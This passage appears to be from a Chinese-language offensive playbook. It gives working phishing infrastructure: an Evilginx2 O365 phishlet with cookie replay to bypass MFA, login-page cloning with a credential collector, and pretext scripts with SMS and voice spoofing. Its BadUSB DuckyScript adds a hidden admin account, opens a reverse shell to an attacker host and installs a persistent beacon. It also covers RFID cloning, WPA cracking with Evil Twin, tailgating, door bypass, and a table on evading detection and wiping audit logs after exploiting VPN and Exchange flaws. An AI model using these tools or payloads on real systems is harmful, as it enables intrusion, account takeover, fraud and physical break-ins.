# 第三方中继（共享 IP、内容扫描，过 DMARC 靠它自己的对齐域）
curl -s --user "api:[MG_KEY]" "https://api.mailgun.net/v3/mg.[CANDIDATE_DOMAIN]/messages" \
  -F from='IT Support <it@[CANDIDATE_DOMAIN]>' \
  -F to='victim@[DOM]' -F subject='[Action required] MFA re-enrollment' -F text='...'
curl -s -X POST "https://api.sendgrid.com/v3/mail/send" \
  -H "Authorization: Bearer [SG_KEY]" -H 'Content-Type: application/json' \
  -d '{"personalizations":[{"to":[{"email":"victim@[DOM]"}]}],"from":{"email":"it@[CANDIDATE_DOMAIN]"},"subject":"...","content":[{"type":"text/plain","value":"..."}]}'
```

```bash
# IP 预热：按天阶梯放量，先打自家种子箱测回执
# D1 50 封 → D2 200 → D3 800 → D4 2000 → D5 5000，每档看 421/550 比例
for i in $(seq 1 50); do
  swaks --to "seed$i@[SEED_DOMAIN]" --from "it@[CANDIDATE_DOMAIN]" --server [ATT] --body "warmup $i" --silent 3
done
grep -c 'status=sent' /var/log/mail.log
grep -Eo 'status=(bounced|deferred)' /var/log/mail.log | sort | uniq -c
```

**判据**：预热档位内 `deferred` 占比 <5% 才升档；`dig +short TXT mail._domainkey.[CANDIDATE_DOMAIN]` 能查到刚贴的 2048 位公钥 → DKIM 对齐可用；`curl https://[CANDIDATE_DOMAIN]` 返回自建页而非 CF 错误页 → 前端就绪。

### 3.15 Evilginx2 反代抓 cookie + 2FA 完整配置

```bash
git clone https://github.com/kgretzky/evilginx2 /opt/evilginx2
cd /opt/evilginx2 && make
./bin/evilginx -p ./phishlets -developer

# ---- evilginx 交互命令行 ----
config domain [CANDIDATE_DOMAIN]
config ip [ATT]
config js 1
config unauth_url https://[CANDIDATE_DOMAIN]/404.html
phishlets hostname o365 login.[CANDIDATE_DOMAIN]
phishlets enable o365
lures create o365
lures edit 0 redirect_url https://www.office.com/
lures edit 0 hostname login.[CANDIDATE_DOMAIN]
lures get-url 0
sessions
```

**phishlet 写法（O365 最小可用版，`phishlets/o365-custom.yaml`）**

```yaml
author: '@ops'
min_ver: '3.0.0'
proxy_hosts:
  - {phish_sub: 'login', orig_sub: 'login', domain: 'microsoftonline.com', session: true, is_landing: true}
  - {phish_sub: 'aadcdn', orig_sub: 'aadcdn', domain: 'msftauth.net', session: false, is_landing: false}
sub_filters:
  - {triggers_on: 'login.microsoftonline.com', orig_sub: 'login', domain: 'microsoftonline.com',
     search: 'https://login\.microsoftonline\.com', replace: 'https://{hostname}',
     mimes: ['text/html','application/json','application/javascript']}
auth_tokens:
  - domain: '.microsoftonline.com'
    keys: ['ESTSAUTH', 'ESTSAUTHPERSISTENT', 'ESTSAUTHLIGHT']
    type: 'cookie'
  - domain: '.login.microsoftonline.com'
    keys: ['ESTSAUTH', 'ESTSAUTHPERSISTENT']
    type: 'cookie'
auth_urls:
  - '/common/SAS/ProcessAuth'
  - '/common/login'
credentials:
  username: {key: 'loginfmt', search: 'loginfmt', type: 'post'}
  password: {key: 'passwd', search: 'passwd', type: 'post'}
login:
  domain: 'login.microsoftonline.com'
  path: '/common/oauth2/authorize'
```

```bash
# 抓到的 session 导出与复用
# evilginx 面板：sessions → 选目标 → 复制 cookie 串
curl -sk -b 'ESTSAUTH=[COOKIE]; ESTSAUTHPERSISTENT=[COOKIE2]' \
  "https://outlook.office.com/owa/?realm=[DOM]" -o /dev/null -w '%{http_code}\n'
# 200 且重定向到 /mail/ → 会话可用，直接接管邮箱（无需密码和 2FA）
```

**判据**：`sessions` 列表出现 `username=... password=... tokens=3`；用导出 cookie 请求 `outlook.office.com/owa/` 返回 200 且落到 `/mail/inbox` → 反代抓取成功。FIDO2/条件访问强制合规设备的租户，反代后仍被拦在 `/mail` 之前，改走设备码钓鱼（`lures create` 换 `device-code` 类 phishlet）。

### 3.16 落地页克隆 / Cloudflare 前置 / 短链

```bash
# 克隆（保留相对路径，去掉 SRI）
httrack -O ./landing -%v -%P "https://[TARGET_SSO]/login" --user-agent "Mozilla/5.0"
# 或
goclone "https://[TARGET_SSO]/login" -o ./landing
grep -rl 'integrity=' ./landing | xargs -r sed -i 's/ integrity="[^"]*"//g'
grep -rl 'action="https://[TARGET_SSO]' ./landing | xargs -r sed -i 's#action="[^"]*"#action="/collect.php"#g'
```

```bash
# Cloudflare 前置（隐藏源站，TLS 由 CF 终结，WAF 规则自己写）
cloudflared tunnel --url http://127.0.0.1:8080
# Worker 反代（无源站，纯 CF 内执行）
curl -X PUT "https://api.cloudflare.com/client/v4/accounts/[ACC]/workers/scripts/phish" \
  -H "Authorization: Bearer [CF_KEY]" -H 'Content-Type: application/javascript' \
  --data 'addEventListener("fetch", e => e.respondWith(fetch("https://[ORIGIN]" + new URL(e.request.url).pathname, {method: e.request.method, headers: e.request.headers, body: e.request.body})))'
```

```bash
# 短链（bitly / is.gd / 自建跳转）
curl -s -X POST https://api-ssl.bitly.com/v4/shorten \
  -H "Authorization: Bearer [BITLY]" -H 'Content-Type: application/json' \
  -d '{"long_url":"https://login.[CANDIDATE_DOMAIN]/[LURE_ID]","domain":"bit.ly"}'
curl -s "https://is.gd/create.php?format=simple&url=https://login.[CANDIDATE_DOMAIN]/[LURE_ID]"
```

**判据**：克隆页在无 cookie 的浏览器里与目标登录页逐像素对照（DevTools 覆盖对比）无差异；提交一次假凭据后 `/var/log/nginx/access.log` 有 `POST /collect.php` 且 collector 落了 `username/password` 字段 → 链路通。

---

## 四、社工话术与投递

### 4.17 pretext 三要素 + 四个剧本

**三要素**（缺一条，回信率直接腰斩）

1. **身份**：发件域与目标业务相邻（`[DOM]-helpdesk.com` 类）、署名带真实工号格式、邮件签名照抄目标官网的部门结构。
2. **理由**：说清「为什么是你收到这封」——你在某次工单里留过邮箱 / 你是该系统的 3 个 owner 之一 / 上月培训你未签到。理由要能被收件人自己验证（他确实报过工单）。
3. **紧迫性**：给一个具体截止时刻（`今日 18:00 前`）+ 一个可量化的后果（`账号将在 18:00 后被停用，历史邮件保留 30 天`）。不给「尽快」，给时间点。

**剧本 1｜IT 支持（MFA 重注册）**

```text
主题： [Action required] 你的 MFA 设备需在今日 18:00 前重新注册
正文： 我们在 03-11 的合规扫描中发现你账号绑定的验证器已离线 21 天。
       请在今日 18:00 前完成重新注册，超时后账号将被临时停用（邮件保留 30 天）。
       注册入口：https://login.[CANDIDATE_DOMAIN]/mfa
       —— 王XX / IT Service Desk / 分机 8021
技术配套：Evilginx 反代抓 ESTSAUTH；落地页先展示「设备已离线」逼真报错，再引导登录
```

**剧本 2｜供应商（发票/合同附件）**

```text
主题： 关于 PO-2026-0417 发票签收确认（附对账单）
正文： 附件为 3 月对账单与发票扫描件，请核对金额后在今日内回签。
       若金额有异议，请直接回复本邮件，我司财务将在 17:30 前处理。
       —— 张X / 应收会计 / XX 供应链有限公司
技术配套：ISO 内放 LNK（图标为 PDF）；zip 密码在正文给「解压密码：2026」绕过内容扫描
```

**剧本 3｜审计（合规问卷）**

```text
主题： 2026 年度信息安全自查表（部门接口人专属链接）
正文： 按集团要求，各部门接口人须在 3 月 20 日前完成自查表填写。
       你的专属链接已生成（一次性，转发无效）：https://[CANDIDATE_DOMAIN]/audit?t=[TOKEN]
技术配套：链接指向伪造 SSO 登录页，登录后回显「问卷加载中」并跳真问卷
```

**剧本 4｜HR（薪资调整）**

```text
主题： 2026 年 Q1 绩效调薪通知（个人版，请勿转发）
正文： 你的调薪明细已生成，请在今日内登录 HR 系统确认；未确认将按原薪档执行。
       查看明细：https://[CANDIDATE_DOMAIN]/hr/pay?e=[BASE64_EMAIL]
技术配套：短链 + 二维码（手机扫，绕开桌面邮件网关的 URL 重写）
```

**判据**：同一批次发出 20 封后 4 小时内落地页 `GET /` 命中 >3、`POST /collect.php` 命中 >0 → 剧本有效；回信里出现「我确实报过工单」类内容 → 理由要素命中。

### 4.18 水坑 — 行业常用站点的第三方脚本

```bash
# 找目标行业高频站点与其第三方脚本
curl -s "https://[INDUSTRY_PORTAL]" | grep -Eo 'src="https?://[^"]+\.js[^"]*"' | sort -u
subfinder -d [INDUSTRY_PORTAL_DOMAIN] -silent | httpx -silent -mc 200 | head -50
# 统计脚本参数注入点（referer 回显、站内搜索回显）
curl -s "https://[INDUSTRY_PORTAL]/search?q=<script src=//[ATT]/h.js></script>" | grep -c 'h.js'
```

供应链落点（按可控性排序）：过期未续费的第三方 CDN 域（抢注后原站外链直接拉攻击者 JS）、统计/客服插件后台弱口令、CMS 插件上传点、被收购后停更的 jQuery 插件。

```bash
# BeEF 挂 hook，等目标段内浏览器上线
cd /opt/beef && ./install && ./beef
# hook 注入后
curl -s "https://[INDUSTRY_PORTAL]/" | grep -c 'hook.js'
```

**判据**：目标员工出口 IP 段在 `[ATT]` 的 access.log 里出现 `GET /h.js` 且 UA 为内网 Chrome/Edge → 目标段内有人访问过被污染页面，浏览器已上线 BeEF 面板。

### 4.19 短信 / 语音钓鱼技术侧 + 二维码钓鱼

```bash
# Twilio 直发（可换号码池，短链必须用独立短域）
curl -X POST "https://api.twilio.com/2010-04-01/Accounts/[SID]/Messages.json" \
  --data-urlencode "From=+1[NUM]" --data-urlencode "To=+86[PHONE]" \
  --data-urlencode "Body=[DOM] 安全提醒：你的账号在异地登录，若非本人操作请 30 分钟内验证 https://[SHORT]" \
  -u "[SID]:[TOKEN]"
# SMPP 直连 SMSC（发件号码可伪造为银行/运营商号段）
python3 - <<'PY'
import smpplib.client, smpplib.consts, smpplib.gsm
c = smpplib.client.Client('[SMSC]', 2775)
c.connect(); c.bind_transmitter(system_id='[SYS]', password='[PW]')
p = c.send_message(source_addr_ton=smpplib.consts.SMPP_TON_INTL, source_addr='95588',
                   dest_addr_ton=smpplib.consts.SMPP_TON_INTL, destination_addr='[PHONE]',
                   short_message='...'.encode(), registered_delivery=True)
c.unbind(); c.disconnect()
PY
```

```bash
# 语音钓鱼：Asterisk 自建 IVR，主叫号伪造 + 转人工
# /etc/asterisk/pjsip.conf  ->  [trunk] type=registration ...  ; /etc/asterisk/extensions.conf
cat >> /etc/asterisk/extensions.conf <<'EOF'
[ivr]
exten => _X.,1,Answer()
 same => n,Playback(it-security-reset)
 same => n,Read(DTMF,,1,,,5)
 same => n,GotoIf($["${DTMF}"="1"]?agent:hang)
 same => n(agent),Dial(PJSIP/1001)
 same => n(hand),Hangup()
EOF
sipp -sf uac_ivr.xml [SIP_PROVIDER]:5060 -m 1 -s [PHONE]
```

```bash
# 二维码：会议室门口「扫码连 Wi-Fi」/ 食堂点餐 / 停车缴费
qrencode -s 8 -m 2 -o qr-meeting.png "https://login.[CANDIDATE_DOMAIN]/wifi?loc=[SITE]"
qrencode -t ANSIUTF8 "https://login.[CANDIDATE_DOMAIN]/pay?t=[TOKEN]"
```

**判据**：SMS 侧 `status=queued|sent` 且落地页移动 UA 命中率 >60%（说明扫的是手机）→ 通道有效；语音侧 IVR 按键 `1` 触发 `Dial(PJSIP/1001)` 且坐席接到电话 → 转人工链路通，可在坐席侧直接索要 OTP。

### 4.20 内部钓鱼 — 拿到一个邮箱后的信任链利用

```bash
# 1) 用已控 mailbox 拉最近会话，做回复链劫持（比新发信用高出数倍）
curl -s "https://graph.microsoft.com/v1.0/me/messages?\$top=20&\$select=id,subject,from,receivedDateTime" \
  -H "Authorization: Bearer [TOKEN]" | jq -r '.value[] | "\(.id) \(.subject)"'
curl -s -X POST "https://graph.microsoft.com/v1.0/me/messages/[ID]/reply" \
  -H "Authorization: Bearer [TOKEN]" -H 'Content-Type: application/json' \
  -d '{"message":{"body":{"contentType":"html","content":"<p>补充材料见附件，请今日内确认。</p>"},"toRecipients":[{"emailAddress":{"address":"colleague@[DOM]"}}]}}'
# 2) 附件走 OneDrive 共享链（同租户内不触发外部附件拦截）
curl -s -X PUT "https://graph.microsoft.com/v1.0/me/drive/root:/invoice.iso:/content" \
  -H "Authorization: Bearer [TOKEN]" --data-binary @invoice.iso
# 3) 会议邀请（.ics 里塞 URL，日历提醒强化紧迫性）
```

```text
信任链优先级（从高到低）：
同部门同事的回复链  →  跨部门工单系统通知  →  HR/财务群发  →  外部供应商  →  陌生发件人
同租户内发信不走外部网关，SPF/DKIM 天然对齐，Outlook 不显示「外部发件人」横幅
```

**判据**：回复链邮件在目标收件箱里与原始线程合并（同一 Conversation ID），且邮件头无 `X-MS-Exchange-Organization-AuthAs: Anonymous` → 内部信任已借用；OneDrive 共享链点击后落 `1drv.ms` 域，网关日志里是白名单域。

---

## 五、物理与近场

### 5.21 BadUSB — DuckyScript 完整 payload（加账号 + 反弹 shell）

```text
REM ===== 阶段一：静默加本地管理员 + 开 RDP + 放行防火墙 =====
DELAY 1500
GUI r
DELAY 700
STRING powershell -w hidden -nop -ep bypass -c "$u='svc-backup';$p='P@ssw0rd!2026';net user $u $p /add;net localgroup administrators $u /add;net localgroup 'Remote Desktop Users' $u /add;net localgroup 'Remote Desktop Users' $u /add;Set-ItemProperty 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name fDenyTSConnections -Value 0;Enable-NetFirewallRule -DisplayGroup 'Remote Desktop';iex(iwr -UseB http://[ATT]/r.ps1)"
ENTER
DELAY 6000
REM ===== 阶段二：反弹 shell 兜底（RDP 被封时用） =====
GUI r
DELAY 700
STRING powershell -w hidden -nop -c "$c=New-Object Net.Sockets.TCPClient('[ATT]',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$o=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($o);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
ENTER
REM ===== 阶段三：收尾（清 PSReadLine 历史 + 关窗口） =====
DELAY 2500
STRING Remove-Item (Get-PSReadlineOption).HistorySavePath -EA 0; exit
ENTER
```

```powershell
# r.ps1（二段载荷，落 AppData 后自启）
iwr -UseB http://[ATT]/beacon.exe -OutFile "$env:APPDATA\svchost.exe"
New-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'WindowsHelper' -Value "$env:APPDATA\svchost.exe" -PropertyType String -Force
Start-Process "$env:APPDATA\svchost.exe"
```

```bash
# 生成器侧（Digispark/Rubber Ducky 通用）
# duckencoder / duck2spark：把 payload.txt 编译成 inject.bin
java -jar duckencoder.jar -i payload.txt -o inject.bin
# Rubber Ducky 直接放 payload.dd；Digispark 用 Arduino IDE 烧 digikeyboard 示例
```

**判据**：目标机 `net user svc-backup` 存在且属于 `Administrators`；`netstat -ano | findstr :3389` 有 LISTENING；`[ATT]` 侧 `nc -lvnp 4444` 收到 `PS C:\Users\[USER]>` 提示符。

### 5.22 RFID / NFC — mfoc 破解 Mifare Classic + Proxmark 克隆

```bash
# 手机/NFC 读卡器侧
nfc-list
mfoc -O card.mfd                        # 默认密钥集自动解全部扇区
mfoc -O card.mfd -P 500                 # 慢速模式，烂卡用
mfcuk -C -R 0:A -w 250                  # 全加密无默认键时走 darkside
nfc-mfclassic r a card.mfd dump.mfd     # 读，a=keyA
nfc-mfclassic w a card.mfd dump.mfd     # 写回（需 magic card，UID 可写）
```

```bash
# Proxmark3 侧（更稳，支持 UID 克隆与 125kHz）
hw tune
hf 14a scan
hf mf autopwn                           # chk → darkside → nested → dump 一把梭
hf mf chk --1k -f /usr/share/proxmark3/dictionaries/mfc_default_keys.dic
hf mf dump -f card_dump.bin
hf mf restore -f card_dump.bin --uid 11223344
hf mf csetuid -u 11223344               # 中国魔术卡改 UID
# 125kHz HID Prox（门禁大头）
lf hid read
lf hid clone -w H10301 --fc 123 --cn 45678
lf search
```

**判据**：`mfoc` 输出 `Found keys: ... 16/16` 且 `card.mfd` 大小 1024/4096 字节 → 全扇区破解成功；`hf mf restore --uid` 后原读卡器对克隆卡亮绿灯并响一声 → 克隆可用（UID 卡必须用 magic card，普通卡 UID 写不进）。

### 5.23 无线 — hcxdumptool 抓握手 + hashcat 22000 + Evil Twin

```bash
# 抓握手/PMKID
airmon-ng start wlan0
hcxdumptool -i wlan0mon -o dump.pcapng --enable_status=1
hcxdumptool -i wlan0mon -o pmkid.pcapng --enable_status=3 -c [CH]
# 转 22000 格式
hcxpcapngtool -o hash.hc22000 -E essid.txt dump.pcapng
wc -l hash.hc22000
# 跑字典 / 掩码
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt -w 4
hashcat -m 22000 hash.hc22000 -a 3 '?d?d?d?d?d?d?d?d'
hashcat -m 22000 hash.hc22000 -a 6 dict.txt '?d?d?d?d'
hashcat -m 22000 --show hash.hc22000
```

```bash
# Evil Twin + captive portal
airbase-ng -e "Corp-Guest" -c 6 wlan0mon
# 或 hostapd-mana（带 EAP 抓取）
hostapd-mana /etc/hostapd-mana.conf
# 或 wifiphisher（自带 portal 模板）
wifiphisher -aI wlan0 -eI eth0 -p firmware-upgrade
# 或 bettercap
bettercap -iface wlan0 -eval "set wifi.ap.ssid Corp-Guest; set wifi.ap.channel 6; wifi.ap on"
# captive portal 的 DNS/NAT 侧（把一切 80 拽到 portal）
nft add table ip nat
nft add chain ip nat pre '{type nat hook prerouting priority 0;}'
nft add rule ip nat pre tcp dport 80 redirect to :8080
dnsmasq --interface=at0 --dhcp-range=10.0.0.10,10.0.0.50,12h --address=/#/10.0.0.1
```

**判据**：`hash.hc22000` 行内出现 `WPA*01*`(PMKID) 或 `WPA*02*`(握手) 且 `hashcat --show` 打出明文 → 密钥到手；Evil Twin 侧客户端连上后 `curl http://connectivitycheck.gstatic.com/generate_204` 被 302 到 portal → 自动弹窗生效。

### 5.24 物理进入 — 尾随话术 + 门禁旁路

```text
尾随话术（按成功率排）：
1. 双手抱箱/抱显示器，停在门外等，眼神交流后点头 —— 对方 90% 会刷卡并帮顶门
2. 打电话（"我在楼下了，门禁卡忘在工位，你下来接我一下"），跟着前面的人走进去
3. 挂一根别家公司的工牌挂绳 + 手里拿快递单，"送 XX 部门的件"
4. 雨天收伞、手上拿咖啡，制造「腾不出手」的物理理由
5. 会议时段（9:30-10:00、14:00-14:30）跟着一群人走，走队伍中段而不是队尾
回避：不在前台正面停留超过 8 秒，不对视超过 1 秒，不解释自己的身份（越解释越可疑）
```

```bash
# 门禁旁路技术侧
# 125kHz HID：见 5.22（Proxmark lf hid clone）
# 13.56MHz MIFARE/DESFire：见 5.22（mfoc/autopwn）
# REX 出门按钮：铁丝/衣架从门缝伸入按压（门底缝 >8mm 即可）
# 电磁锁（fail-secure）：钕磁铁贴锁体侧面吸合，先断电再开门
# crash bar 门：门缝楔入三角片 + 气压顶开
# 玻璃门锁：门轴侧撬开装饰盖，直接拨动锁舌连杆
# 尾随后的第二道：电梯需刷卡 → 走消防通道（多数楼栋消防门为 push-to-exit 且无门磁）
```

**判据**：读卡器绿灯 + 单声蜂鸣 + 门吸释放声 → 克隆卡通过；门磁指示灯由红转绿且 10 秒内无告警蜂鸣 → 旁路成功；进入后 `iw dev` 能搜到内网 SSID 且 `arp -a` 有网关 MAC → 已在目标办公网内。

---

## 六、检测对照 + 选型

### 6.1 检测对照表

| 目标 | 日志/流量特征 | 规避要点 |
| --- | --- | --- |
| CitrixBleed | NS 日志 `AAA_PARSE_ERROR`、单 IP 高频 `/oauth/idp/.well-known/openid-configuration`、Host 头长度 >8KB | Host 长度控制在 24KB 单发，每目标 ≤3 次，换源 IP，间隔 >10 分钟 |
| CVE-2019-19781 | `newbm.pl` 的 POST、`/vpns/portal/*.xml` 首次访问、`smb.conf` 读取 | 先读 `smb.conf` 判活再打，模板内容里用 `print` 不用 `system` 减少 WAF 特征 |
| Ivanti 46805/21887 | URI 含 `../` 的 `/api/v1/totp/*`、`keys-status/` 带分号、`system-information` 无 cookie 200 | 分号用 `%3B`，命令输出量 <2KB，成功即停手清 `silverpearl.pm` 时间戳 |
| FortiGate 13379 | `fgt_lang` 参数含 `../`、`dev/cmdb/sslvpn_websession` 路径 | 用 `//` 与 `%2f` 混排；只读一次，读到即停 |
| F5 1388/46747 | `/mgmt/tm/util/bash` 带 `X-F5-Auth-Token`、AJP 前置包、TMOS 审计日志 `audit` 表新增 bash 调用 | 打完删审计：`tmsh modify sys audit ...`；改配置面而非反复打 bash |
| PAN-OS 3400 | `hipreport.esp` 的 SESSID 含 `/`、webroot images 下新增文件、sslvpnd 子进程 fork | 输出文件写到 images 后立刻 `rm`，命令串用 base64 包裹 |
| Nginx alias 穿越 | URI 含 `/img../`、`%2e%2e`、双斜杠、`..;/` | 打之前先用无害路径测 WAF；`--path-as-is` 关掉 curl 归一化 |
| Apache 41773 | `/cgi-bin/.%2e/` 前缀、`%%32%65` 变体 | 2.4.49 优先直接 RCE，别停留在读文件 |
| ProxyLogon | `/ecp/default.flt` 带 `X-AnonResource`/`X-BEResource` Cookie、ECP 500 含 `NegotiateSecurityContext` | 一次 SSRF 拿到票据后转本地 ECP 操作，减少外部请求次数 |
| ProxyShell | `/autodiscover/autodiscover.json?@x` 型 URI、`/powershell` 带 `X-Rps-CAT`、`New-MailboxExportRequest` 事件 1007 | 用已有的合法 ExportRequest 模板参数，文件写进 `aspnet_client` 而非 `wwwroot` 根 |
| Exchange 后渗透 | 4662 对域对象 WriteDacl、`Exchange Windows Permissions` 成员变更 4728、DCSync 的 DS-Replication-Get-Changes | 加人后立即 `Remove-ADGroupMember`，DCSync 只取 krbtgt + 目标账号 |
| Evilginx 反代 | 证书 CN 与登录域不符、`/common/SAS/ProcessAuth` 后紧跟同 IP 的 OWA 访问、TLS JA3 非浏览器 | 用真证书 + CF 前置；抓完 cookie 后 3 分钟内登录，别留 session 在面板 |
| 附件投递 | ISO/VHD 附件、`.lnk` 双扩展、OneNote 带嵌入对象、HTML 里 `atob` + `Blob` | 打包 zip 加密（正文给密码），文件名补空格到 60+ 字符 |
| 直投邮件 | SPF `~all` 域从陌生 IP 发信、`Authentication-Results` 的 `spf=softfail` | 换发信 IP + 用子域（`mail.[DOM]`）做信封域，避开主域信誉 |
| BadUSB | 4768/4624 类型 2 登录、`net user /add` 事件 4720 + 4732、RDP 端口新开 | 用已存在的服务名做账号名、失败两次即停、不在域控所在段用 |
| RFID 克隆 | 门禁系统重复 UID 刷卡（同卡号两地 5 分钟内） | 克隆卡与原卡不同时在线；改 UID 后先测一次小额门 |
| Evil Twin | 同 SSID 双 BSSID、大量 deauth、DHCP 由陌生网关应答 | 用 PMKID 被动抓代替 deauth；portal 页仿目标品牌但域名不同 |

### 6.2 选型表（8 条首选路径）

按「暴露面 + 规模 + 成熟度」定位，每条给首选路径与第一步动作。

| # | 暴露面 | 规模 | 成熟度 | 首选路径 | 第一步 |
| --- | --- | --- | --- | --- | --- |
| 1 | SSL-VPN 对外（Citrix/Ivanti/Forti/F5 任一） | 500-5000 人 | 有 SOC，边界设备补丁滞后 1-2 季 | 打设备本体：CitrixBleed 读会话 → 3519 落 shell；Ivanti 46805+21887 一把梭 | `curl -sk https://[T]/vpn/index.html` / `/dana-na/auth/url_default/welcome.cgi` 判产品，再对版本表 |
| 2 | 只有 Exchange/OWA 对外 | 1000-20000 人 | 补丁跟得紧（CU 最新） | 放弃设备洞，走附件投递 + Evilginx 反代抓 token | `curl -skI https://[T]/owa/` 看 `X-OWA-Version` 定补丁级别 |
| 3 | Exchange 对外且 CU 落后 | 500-5000 人 | 无 SOC 或日志不集中 | ProxyShell 三洞链直落 webshell → Exchange 机器账号 → WriteDacl → DCSync | `/autodiscover/autodiscover.json?@x/owa/` 判 34473 |
| 4 | 门户/SSO 对外，无 VPN | 2000+ 人 | 有 WAF + 条件访问 | 反代钓鱼（Evilginx + 真证书 + CF）绕过 MFA，直接拿会话进 OWA | `phishlets enable o365` 后先打自家测试租户验 phishlet |
| 5 | 无任何对外服务（纯内网办公） | <500 人 | 无邮件网关深度检测 | 物理 + BadUSB：尾随进楼 → 会议室/前台机器插 Ducky 加账号开 RDP | 先踩点记录门禁型号与会议时段，再备 Ducky 与克隆卡 |
| 6 | 大型园区 + 员工 Wi-Fi 对外可见 | 5000+ 人 | 有 NAC 但访客网独立 | Evil Twin 仿访客 SSID + captive portal 抓员工 AD 凭据 | `hcxdumptool` 先被动抓 PMKID，portal 只对连上来的客户端开 |
| 7 | 多分支 + 无线覆盖外溢到停车场 | 1000-10000 人 | 分支 IT 薄弱 | 分支侧无线 → 分支网段 → 找分支到总部的 IPsec/MPLS 信任关系 | `airodump-ng` 扫分支 BSSID，比对总部 SSID 命名规律 |
| 8 | 邮件网关强（ATP + DMARC reject + 附件沙箱） | 任意 | 高 | 换通道：短信/语音（OTP 直索）+ 供应商侧水坑 + 二维码 | 先用 `dnstwist` 批量注册同形域，挑未被拦的域做 landing |

```text
组合走法（外网首洞的最短路径）：
1) 一面 VPN + 一面邮件 → 先打 VPN（未认证 RCE 一步到位），邮件只做备份通道
2) 只有邮件 → ProxyShell（CU 旧）/ Evilginx（CU 新）二选一，按 2.10 判据分流
3) 全封死 → 物理 + 无线，用 5.23 的 PMKID 被动抓 + 5.24 尾随，别在网络上耗时间
```

---

**关联卡**：`credential-lateral/`（拿到边界 shell 后的凭据提取与横向）、`persistence/`（设备与主机的持久化矩阵）、`c2-covert/`（DNS/域前置出网）、`web-advanced/`（边界设备管理面之外的反代与走私手法）。
